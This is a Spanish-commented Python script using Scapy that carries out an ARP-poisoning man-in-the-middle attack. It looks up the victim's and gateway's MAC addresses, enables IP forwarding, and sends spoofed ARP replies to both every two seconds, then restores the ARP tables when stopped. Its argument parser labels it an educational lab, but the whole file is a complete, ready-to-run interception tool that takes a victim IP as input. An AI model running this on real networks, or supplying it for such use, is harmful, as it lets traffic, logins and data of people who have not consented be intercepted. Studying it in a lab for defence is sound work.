# Script-ataque-MitM-mediante-ARP.
#!/usr/bin/env python3
from scapy.all import *
import argparse
import time
import sys
 
# Obtiene la dirección MAC de un host mediante ARP Request
def get_mac(ip, iface):
    arp_req   = ARP(pdst=ip)
    broadcast = Ether(dst='ff:ff:ff:ff:ff:ff')
    answered, _ = srp(broadcast/arp_req, timeout=2, iface=iface, verbose=False)
    for sent, received in answered:
        return received[Ether].src
    return None
 
# Ejecuta el envenenamiento ARP de forma continua
def poison_arp(victim_ip, gateway_ip, iface):
    victim_mac  = get_mac(victim_ip,  iface)
    gateway_mac = get_mac(gateway_ip, iface)
 
    if not victim_mac or not gateway_mac:
        print('[-] No se pudo obtener MAC. Verifica conectividad.')
        sys.exit(1)
 
    print(f'[*] Víctima: {victim_ip} ({victim_mac})')
    print(f'[*] Gateway: {gateway_ip} ({gateway_mac})')
    print('[*] Iniciando ARP Poisoning... Ctrl+C para detener')
 
    import os
    # Habilita el reenvío de paquetes (IP forwarding)
    os.system('echo 1 > /proc/sys/net/ipv4/ip_forward')
 
    try:
        count = 0
        while True:
            # Engaña a la víctima: le dice que la MAC del gateway es la del atacante
            send(ARP(op=2, pdst=victim_ip,  hwdst=victim_mac,  psrc=gateway_ip), verbose=False, iface=iface)
            # Engaña al gateway: le dice que la MAC de la víctima es la del atacante
            send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=victim_ip),  verbose=False, iface=iface)
            count += 1
            print(f'[+] Paquetes enviados: {count} - {time.strftime("%H:%M:%S")}')
            time.sleep(2)
 
    except KeyboardInterrupt:
        print('\n[*] Restaurando tablas ARP...')
        # Restaura las tablas ARP originales en ambos extremos
        send(ARP(op=2, pdst=victim_ip,  hwdst=victim_mac,  psrc=gateway_ip, hwsrc=gateway_mac), count=5, verbose=False, iface=iface)
        send(ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=victim_ip,  hwsrc=victim_mac),  count=5, verbose=False, iface=iface)
        print('[*] Tablas restauradas. Ataque detenido.')
 
# Argparse: parseo de parámetros de línea de comandos
parser = argparse.ArgumentParser(description='ARP MitM Attack - Lab educativo')
parser.add_argument('-i', '--iface',   required=True, help='Interfaz de red')
parser.add_argument('-v', '--victim',  required=True, help='IP de la víctima')
parser.add_argument('-g', '--gateway', required=True, help='IP del gateway')
args = parser.parse_args()
poison_arp(args.victim, args.gateway, args.iface)
